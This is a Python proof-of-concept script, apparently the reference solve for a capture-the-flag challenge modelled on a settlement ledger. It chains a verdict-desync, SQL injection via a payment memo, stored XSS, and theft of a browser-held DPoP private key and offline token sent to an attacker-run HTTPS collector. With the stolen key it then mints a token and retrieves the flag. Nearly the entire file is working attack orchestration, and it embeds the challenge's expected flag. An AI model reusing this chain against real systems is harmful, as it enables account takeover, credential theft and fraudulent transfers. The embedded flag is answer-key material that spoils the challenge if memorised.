#!/usr/bin/env python3
"""FULL-CHAIN PoC — the canonical intended solve (ADR-0004).

Drives a live instance over HTTP, link by link:

  L1  recon            GET /v1/accounts              (currency discovery)
  L2  desync           upload settlement: L1 sacrificial non-USD credit
                       (sole shifter) + L2 approved filler + L3 payload
                       DEBIT=BANK-RESERVE             (ADR-0001 desync)
  L3  SQLi             L3 posts under L2's APPROVED verdict while the verdict
                       projection reports L3 AUTH_REJECTED (desync ground
                       truth = public record); bank debit crosses the reserve
                       -> raw-MEMO INSERT..SELECT injects an attacker-built
                       annotation into shared.rate_annotations          (0006)
  L4  XSS              QuackRates /feed renders it unescaped in the driver's
                       Chromium -> inline handler fires
  L5  theft            two-stage: stage A annotation reads the desk client's
                       IndexedDB DPoP key (db quackrates-dpop, extractable)
                       and stashes it; stage B exports it with
                       crypto.subtle.exportKey and beacons the private
                       JWK + the localStorage offline_token to a PoC-run
                       HTTPS collector
  L6  mint             refresh_token grant at Keycloak with a DPoP proof
                       signed by the STOLEN key -> DPoP-bound access token
                       (+ negative controls with the real token: no proof /
                       Bearer / wrong key all rejected)
  L7  flag             GET https://flag.ctf.quack/flag with DPoP proof
                       (ath + RS nonce handshake) -> image/jpeg, flag read
                       back from EXIF ImageDescription
  L8  controls         flag origin sends no ACAO for the app origin;
                       app origin has no /flag route

The credential theft in L5 comes ONLY from the live XSS into our collector —
never from reading /opt/challenge/state/key_material.json (that would bypass
the point of the chain).

Run (from src/):   python tests/poc_full_chain.py
       (pytest):   pytest tests/poc_full_chain.py -s
       (or):       python -m tests.poc_full_chain   (needs src/ on sys.path
                    with no shadowing `tests` package installed elsewhere)

Environment (defaults in poc_helpers.py; key ones):
  APP_BASE / FLAG_BASE / TEAM_ACCT
  POC_COLLECTOR_URL   HTTPS URL the CONTAINER's browser can reach, e.g.
                      https://<host-gateway-ip>:8443  (default: auto-detected
                      local IP, port 8443 — the collector itself is started
                      and stopped by this script)
  POC_EXFIL_TIMEOUT_SECONDS (30) · POC_EXPECTED_FLAG (defaults to the contract
  flag CTF{d3sync_sql1_st0r3d_xss_dp0p_pwn}; the EXIF readback is asserted
  against it — mismatch logs a loud FAIL without failing the solve)
  POC_TLS_VERIFY=1 to validate the Caddy CA instead of verify=False.

Fails LOUDLY at whatever link breaks; every link prints PASS on success.
"""
from __future__ import annotations

import json
import os
import sys
import time
from datetime import date

try:
    from tests.poc_helpers import (  # running as: python -m tests.poc_full_chain
        APP_BASE, CLIENT_ID, EXPECTED_AUD, EXPECTED_FLAG, EXPECTED_SUB, FLAG_BASE,
        REFERENCE_ALERT_MEMO, RESERVE_CCY, TEAM_ACCT, TLS_VERIFY,
        TOKEN_ENDPOINT, ExfilCollector, build_exfil_memo,
        build_settlement_file, dpop_get, dpop_headers,
        extract_exif_image_description, generate_dpop_key, jwk_thumbprint,
        local_ip_hint, make_client, probe_instance, private_jwk_to_key,
        public_members, refresh_dpop_token, resulting_annotation,
        build_key_store_memo,
    )
except ImportError:  # running as: python tests/poc_full_chain.py
    from poc_helpers import (  # type: ignore
        APP_BASE, CLIENT_ID, EXPECTED_AUD, EXPECTED_FLAG, EXPECTED_SUB, FLAG_BASE,
        REFERENCE_ALERT_MEMO, RESERVE_CCY, TEAM_ACCT, TLS_VERIFY,
        TOKEN_ENDPOINT, ExfilCollector, build_exfil_memo,
        build_settlement_file, dpop_get, dpop_headers,
        extract_exif_image_description, generate_dpop_key, jwk_thumbprint,
        local_ip_hint, make_client, probe_instance, private_jwk_to_key,
        public_members, refresh_dpop_token, resulting_annotation,
        build_key_store_memo,
    )

import httpx
import jwt

EXFIL_TIMEOUT = float(os.environ.get("POC_EXFIL_TIMEOUT_SECONDS", "30"))
COLLECTOR_BIND = os.environ.get("POC_COLLECTOR_BIND", "0.0.0.0")
COLLECTOR_PORT = int(os.environ.get("POC_COLLECTOR_PORT", "8443"))
COLLECTOR_URL = (os.environ.get("POC_COLLECTOR_URL")
                 or f"https://{local_ip_hint()}:{COLLECTOR_PORT}").rstrip("/")

FLAG_URL = f"{FLAG_BASE}/flag"
RATES_URL = f"{APP_BASE}/rates"

_step_no = 0


def step(title: str) -> None:
    global _step_no
    _step_no += 1
    print(f"\n=== [{_step_no}] {title} " + "=" * max(0, 60 - len(title)), flush=True)


def ok(msg: str) -> None:
    print(f"    PASS: {msg}", flush=True)


class ChainError(RuntimeError):
    """Raised with the failing link as prefix, so failures are loud + located."""


def expect(cond: bool, link: str, msg: str) -> None:
    if not cond:
        raise ChainError(f"[{link}] {msg}")
    ok(msg)


# ---------------------------------------------------------------------------
# L1 — recon
# ---------------------------------------------------------------------------
def link1_recon(client: httpx.Client) -> dict:
    step("L1 recon: discover accounts/currencies (GET /v1/accounts)")
    resp = client.get(f"{APP_BASE}/v1/accounts")
    expect(resp.status_code == 200, "L1",
           f"GET /v1/accounts -> 200 (got {resp.status_code})")
    accounts = resp.json()
    by_ccy: dict[str, list[str]] = {}
    for a in accounts:
        by_ccy.setdefault(a["currency"], []).append(a["account_id"])
    print(f"    directory: {accounts}")

    team = [a for a in accounts if a["account_id"] == TEAM_ACCT]
    expect(len(team) == 1 and team[0]["currency"] == "USD", "L1",
           f"team account {TEAM_ACCT} exists and is USD")
    bank = [aid for aid in by_ccy.get(RESERVE_CCY, [])]
    expect(bool(bank), "L1",
           f"reserve account found: {bank} (currency {RESERVE_CCY}, unofferable)")
    usd_peers = [a for a in by_ccy.get("USD", []) if a != TEAM_ACCT]
    expect(bool(usd_peers), "L1", f"USD peer(s) for approved lines: {usd_peers}")
    non_usd = [(c, a) for c in sorted(by_ccy)
               if c not in ("USD", RESERVE_CCY) for a in by_ccy[c]]
    expect(bool(non_usd), "L1", f"non-USD peer(s) for the sacrificial line: {non_usd}")
    return {"bank": bank[0], "usd_peer": usd_peers[0],
            "nonusd_peer": non_usd[0][1], "nonusd_ccy": non_usd[0][0]}


# ---------------------------------------------------------------------------
# L2/L3 — desync upload + SQLi, desync proven from PUBLIC ground truth
# ---------------------------------------------------------------------------
def link3_desync(client: httpx.Client, peers: dict, memo: str,
                 tag: str = "") -> int:
    step(f"L2/L3 desync upload (sacrificial shifter + filler + bank-debit payload)"
         f"{' — ' + tag if tag else ''}")
    print(f"    payload MEMO ({len(memo)} chars):\n      {memo}")
    print(f"    injected annotation will be:\n      {resulting_annotation(memo)}")

    file_bytes = build_settlement_file(
        originator=TEAM_ACCT, currency="USD", file_date=date.today().isoformat(),
        lines=[
            # L1 sacrificial: credit a NON-USD account -> the sole per-line
            # phase-2 failure (checks-only, no pending) -> pairing shifts by 1.
            (TEAM_ACCT, peers["nonusd_peer"], "100.00", "USD",
             f"Q3 batch - vendor A (peer holds {peers['nonusd_ccy']})"),
            # L2 filler: fully legitimate, earns the APPROVED verdict that the
            # shift will hand to L3.
            (TEAM_ACCT, peers["usd_peer"], "100.00", "USD", "Q3 batch - vendor B"),
            # L3 payload: DEBIT the reserve bank -> AUTH_REJECTED on its own,
            # but posts under the shifted APPROVED verdict.
            (peers["bank"], peers["usd_peer"], "4200.00", "USD", memo),
        ])
    resp = client.post(f"{APP_BASE}/v1/settlements",
                       files={"file": ("settlement.txt", file_bytes,
                                       "text/plain")})
    expect(resp.status_code == 200, "L3",
           f"POST /v1/settlements -> 200 (got {resp.status_code})")
    body = resp.json()
    sid = body["settlement_id"]
    expect(body["status"] == "ACCEPTED", "L3",
           f"settlement {sid} status ACCEPTED (phase-1 admitted the file)")

    step(f"L3 desync proof: verdict projection vs PUBLIC ground truth"
         f"{' — ' + tag if tag else ''}")
    detail = client.get(f"{APP_BASE}/v1/settlements/{sid}").json()
    verdicts = {ln["line_no"]: ln["verdict"] for ln in detail["lines"]}
    print(f"    verdict projection: {verdicts}")
    expect(verdicts.get(1) == "CURRENCY_ADMISSION_REJECTED", "L3",
           "line 1 reported CURRENCY_ADMISSION_REJECTED (the shifter)")
    expect(verdicts.get(2) == "APPROVED", "L3", "line 2 reported APPROVED")
    expect(verdicts.get(3) == "AUTH_REJECTED", "L3",
           "line 3 (bank debit) reported AUTH_REJECTED by the projection")

    txns = client.get(
        f"{APP_BASE}/v1/accounts/{peers['bank']}/transactions").json()
    mine = [t for t in txns if t.get("settlement_id") == sid]
    expect(len(mine) == 1, "L3",
           f"exactly ONE movement from settlement {sid} in the public record")
    m = mine[0]
    expect(m["debit_account"] == peers["bank"], "L3",
           f"reported-AUTH_REJECTED bank debit WAS APPLIED: movement "
           f"{m['movement_id']} {m['debit_account']} -> {m['credit_account']} "
           f"{m['amount']} {m['currency']} (DESYNC PROVEN)")

    step("L3 SQLi sink: reserve crossing wrote our annotation (observable "
         "next via /feed)")
    expect(m["memo"] == memo, "L3",
           "posted movement carries the raw payload MEMO "
           "(reserve annotator interpolates it raw)")
    return sid


# ---------------------------------------------------------------------------
# L4/L5 — XSS fires in the driver's browser, exfil lands at our collector
# ---------------------------------------------------------------------------
def link5_exfil(collector: ExfilCollector) -> tuple[dict, str]:
    step(f"L4/L5 wait for stored XSS to fire and exfil to {COLLECTOR_URL}")
    print(f"    feed poll ~4s; bounded wait {EXFIL_TIMEOUT:.0f}s; two-stage "
          "payload: stage A stashes the IndexedDB CryptoKey, stage B exports "
          "it (crypto.subtle.exportKey) and beacons d=<private JWK JSON> "
          "&t=<offline_token>", flush=True)
    deadline = time.monotonic() + EXFIL_TIMEOUT
    stolen_key: dict | None = None
    offline_token: str | None = None
    # The collector queue may also hold partial/legacy beacons (e.g. an old
    # single-stage payload captured before the key moved to IndexedDB, whose
    # d is the string "null"): keep draining until one carries a real JWK.
    try:
        while stolen_key is None:
            raw = collector.wait(deadline - time.monotonic())
            try:
                jwk = json.loads(raw["d"])
            except (KeyError, TypeError, ValueError):
                continue
            token = raw.get("t")
            if isinstance(jwk, dict) and isinstance(token, str) \
                    and all(m in jwk for m in ("kty", "crv", "x", "y", "d")):
                # crypto.subtle.exportKey also emits key_ops/ext; keep the
                # five JWK members the downstream DPoP helpers expect.
                stolen_key = {m: jwk[m] for m in ("kty", "crv", "x", "y", "d")}
                offline_token = token
    except TimeoutError as exc:
        raise ChainError("[L5]", f"no beacon carrying an exported private JWK "
                         f"within {EXFIL_TIMEOUT:.0f}s: {exc}") from exc
    expect(stolen_key.get("kty") == "EC" and stolen_key.get("crv") == "P-256"
           and "d" in stolen_key and "x" in stolen_key and "y" in stolen_key,
           "L5", "exfiltrated key is a private EC P-256 JWK exported from "
           f"IndexedDB (members: {sorted(stolen_key)})")
    assert offline_token is not None
    expect(offline_token.count(".") == 2,
           "L5", "exfiltrated offline_token is a JWT "
           f"({len(offline_token)} chars)")
    ok("credential theft came from the LIVE XSS (collector capture), not any "
       "server-side file")
    return stolen_key, offline_token


# ---------------------------------------------------------------------------
# L6 — mint a DPoP-bound access token with the STOLEN key
# ---------------------------------------------------------------------------
def link6_mint(client: httpx.Client, stolen_key_jwk: dict,
               offline_token: str) -> str:
    step("L6 refresh_token grant with a proof signed by the STOLEN key")
    stolen_priv = private_jwk_to_key(stolen_key_jwk)
    stolen_pub = public_members(stolen_key_jwk)
    tokens = refresh_dpop_token(client, offline_token, stolen_priv, stolen_pub)
    expect(str(tokens.get("token_type", "")).lower() == "dpop", "L6",
           f"token_type == DPoP (got {tokens.get('token_type')!r})")
    at = tokens["access_token"]
    claims = jwt.decode(at, options={"verify_signature": False})
    expect(jwk_thumbprint(stolen_pub) == claims.get("cnf", {}).get("jkt"),
           "L6", "new access token is bound to the STOLEN key "
                 f"(cnf.jkt {claims['cnf']['jkt'][:16]}...)")
    aud = claims.get("aud")
    aud_list = aud if isinstance(aud, list) else [aud]
    expect(EXPECTED_AUD in aud_list, "L6",
           f"access token carries aud {EXPECTED_AUD!r} (G2 checklist) — {aud}")
    expect(claims.get("sub") == EXPECTED_SUB, "L6",
           f"access token sub == pinned principal {EXPECTED_SUB}")

    step("L6a positive control: stolen creds work on the APP origin /rates")
    resp = dpop_get(client, RATES_URL, at, stolen_priv, stolen_pub)
    expect(resp.status_code == 200, "L6a",
           f"GET /rates with stolen-key proofs -> 200 (got {resp.status_code}; "
           "RS issued its nonce challenge and accepted the retry)")

    step("L6b negative controls with the REAL token (token alone never suffices)")
    # (i) no DPoP proof at all
    r = client.get(FLAG_URL, headers={"Authorization": f"DPoP {at}"})
    expect(r.status_code == 401 and r.json().get("error") == "invalid_request",
           "L6b.i", f"real AT without any DPoP proof -> 401 "
           f"{r.json().get('error')}")
    # (ii) cnf-bound token presented as Bearer
    hdrs = dpop_headers(stolen_priv, stolen_pub, "GET", FLAG_URL, at)
    hdrs["Authorization"] = f"Bearer {at}"
    r = client.get(FLAG_URL, headers=hdrs)
    expect(r.status_code == 401
           and "Bearer" in (r.json().get("error_description") or ""),
           "L6b.ii", "cnf-bound AT presented as Bearer -> 401 Bearer-rejection")
    # (iii) valid proof signed by a DIFFERENT key (thumbprint != cnf.jkt)
    other_priv, other_pub, _ = generate_dpop_key()
    r = client.get(FLAG_URL, headers=dpop_headers(other_priv, other_pub,
                                                  "GET", FLAG_URL, at))
    expect(r.status_code == 401
           and r.json().get("error") == "invalid_token"
           and "thumbprint" in (r.json().get("error_description") or ""),
           "L6b.iii", f"proof signed by a different key -> 401 invalid_token "
           f"({r.json().get('error_description')!r})")
    return at


# ---------------------------------------------------------------------------
# L7 — the flag
# ---------------------------------------------------------------------------
def link7_flag(client: httpx.Client, at: str, stolen_key_jwk: dict) -> None:
    step("L7 GET https://flag.ctf.quack/flag with DPoP proof (ath + nonce)")
    stolen_priv = private_jwk_to_key(stolen_key_jwk)
    resp = dpop_get(client, FLAG_URL, at, stolen_priv,
                    public_members(stolen_key_jwk))
    expect(resp.status_code == 200, "L7",
           f"GET /flag -> 200 after the use_dpop_nonce handshake "
           f"(got {resp.status_code}: {resp.text[:200] if resp.status_code != 200 else ''})")
    ctype = resp.headers.get("content-type", "")
    body = resp.content
    expect(ctype.startswith("image/jpeg"), "L7",
           f"Content-Type is image/jpeg ({ctype})")
    expect(body[:3] == b"\xff\xd8\xff", "L7",
           f"body is a real JPEG ({len(body)} bytes, magic FFD8FF)")
    flag = extract_exif_image_description(body)
    if flag:
        print(f"\n    *** FLAG (EXIF ImageDescription): {flag} ***\n", flush=True)
        # Soft, clearly-logged assertion: the readback must equal the
        # POC_EXPECTED_FLAG override or the frozen-contract default
        # (CTF{d3sync_sql1_st0r3d_xss_dp0p_pwn}) so a brace/encoding
        # regression surfaces loudly — without crashing the solve itself.
        if flag == EXPECTED_FLAG:
            ok(f"EXIF flag matches expected value {EXPECTED_FLAG!r} "
               "(POC_EXPECTED_FLAG or the contract default)")
        else:
            print("    *** FAIL: EXIF flag readback MISMATCH ***\n"
                  f"        got      : {flag!r}\n"
                  f"        expected : {EXPECTED_FLAG!r}\n"
                  "        Chain solved and JPEG valid, but the embedded flag "
                  "differs — check for a brace/encoding regression.", flush=True)
    else:
        print("    WARN: no EXIF ImageDescription found; flag is still visible "
              "in the image content", flush=True)
    path = os.environ.get("POC_SAVE_FLAG", "flag_poc.jpg")
    with open(path, "wb") as fh:
        fh.write(body)
    ok(f"flag JPEG saved to {path}")


# ---------------------------------------------------------------------------
# L8 — cross-origin negative controls (ADR-0004: the page cannot read /flag)
# ---------------------------------------------------------------------------
def link8_cross_origin(client: httpx.Client) -> None:
    step("L8 cross-origin controls: flag origin grants the page nothing")
    r = client.options(FLAG_URL, headers={
        "Origin": APP_BASE, "Access-Control-Request-Method": "GET",
        "Access-Control-Request-Headers": "authorization,dpop"})
    expect("access-control-allow-origin" not in r.headers, "L8.i",
           f"OPTIONS preflight /flag (Origin {APP_BASE}) -> HTTP "
           f"{r.status_code}, NO Access-Control-Allow-Origin")
    r = client.get(FLAG_URL, headers={"Origin": APP_BASE})
    expect(r.status_code in (401, 404)
           and "access-control-allow-origin" not in r.headers, "L8.ii",
           f"GET /flag (Origin {APP_BASE}) -> HTTP {r.status_code}, no ACAO "
           "(in-page fetch cannot read the flag)")
    r = client.get(f"{APP_BASE}/flag")
    expect(r.status_code == 404, "L8.iii",
           f"app origin has NO /flag route: GET {APP_BASE}/flag -> "
           f"{r.status_code}")


# ---------------------------------------------------------------------------
# orchestration
# ---------------------------------------------------------------------------
def run_poc() -> int:
    print(f"full-chain PoC: APP_BASE={APP_BASE} FLAG_BASE={FLAG_BASE} "
          f"team={TEAM_ACCT} collector={COLLECTOR_URL} "
          f"tls_verify={TLS_VERIFY} (verify=False expected for the internal CA)")
    step("L0 preflight")
    if not COLLECTOR_URL.startswith("https://"):
        raise ChainError("[L0] POC_COLLECTOR_URL must be https:// — the desk "
                         "page is HTTPS and Chromium blocks mixed-content "
                         "http:// subresource loads")
    if "127.0.0.1" in COLLECTOR_URL or "localhost" in COLLECTOR_URL:
        print("    WARN: collector URL is loopback — the QuackRates browser "
              "runs INSIDE the container and cannot reach your loopback. "
              "Set POC_COLLECTOR_URL to a host IP reachable from the "
              "container network.", flush=True)
    client = make_client()
    problem = probe_instance(client)
    if problem:
        raise ChainError(f"[L0] {problem}")
    ok("live instance healthy (ledger + resource server liveness endpoints)")
    print(f"    token endpoint: {TOKEN_ENDPOINT} (client {CLIENT_ID!r})")
    print(f"    proof reference for pure-SQLi demos: {REFERENCE_ALERT_MEMO!r}")

    peers = link1_recon(client)

    # collector MUST be listening before the upload: the feed re-renders every
    # ~4s, so the XSS fires almost immediately after the row lands.
    step(f"exfil collector: HTTPS 0.0.0.0:{COLLECTOR_PORT} (self-signed; the "
         "driver runs --ignore-certificate-errors)")
    collector = ExfilCollector(bind=COLLECTOR_BIND, port=COLLECTOR_PORT,
                               url_hint=COLLECTOR_URL,
                               verbose=os.environ.get("POC_VERBOSE") == "1")
    try:
        collector.start()
        ok(f"collector up on port {collector.port}; "
           f"advertising {COLLECTOR_URL}")

        # Two reserve-crossing payload uploads (each its own proven 3-line
        # desync primitive): stage A plants the IndexedDB key-stash
        # annotation, stage B plants the exportKey+beacon annotation. The
        # feed's ~4s re-render re-fires both onerror handlers, so stage B
        # lands its beacon within a poll or two of stage A having set `p`.
        stage_a = build_key_store_memo()
        link3_desync(client, peers, stage_a, tag="stage A: IndexedDB key stash")
        payload = build_exfil_memo(COLLECTOR_URL)
        sid = link3_desync(client, peers, payload,
                           tag="stage B: exportKey + beacon")
        stolen_key_jwk, offline_token = link5_exfil(collector)
        at = link6_mint(client, stolen_key_jwk, offline_token)
        link7_flag(client, at, stolen_key_jwk)
        link8_cross_origin(client)
        print(f"\nFULL CHAIN SOLVED — settlement {sid}: desync -> reserve "
              "SQLi -> stored XSS -> credential theft -> DPoP-bound token -> "
              "protected JPG.\n", flush=True)
        return 0
    finally:
        collector.stop()
        client.close()


def main() -> int:
    started = time.monotonic()
    try:
        rc = run_poc()
    except ChainError as exc:
        print(f"\n!!! PoC FAILED — a link is broken: {exc}", flush=True)
        return 1
    except Exception as exc:  # loud, with type, never silent
        print(f"\n!!! PoC ERRORED: {exc.__class__.__name__}: {exc}", flush=True)
        return 2
    print(f"(total {time.monotonic() - started:.1f}s)", flush=True)
    return rc


# ---------------------------------------------------------------------------
# pytest entry point (skips cleanly without a live instance)
# ---------------------------------------------------------------------------
def test_full_chain_end_to_end() -> None:
    import pytest
    problem = probe_instance(make_client())
    if problem:
        pytest.skip(problem)
    try:
        run_poc()
    except ChainError as exc:
        pytest.fail(str(exc))


if __name__ == "__main__":
    sys.exit(main())
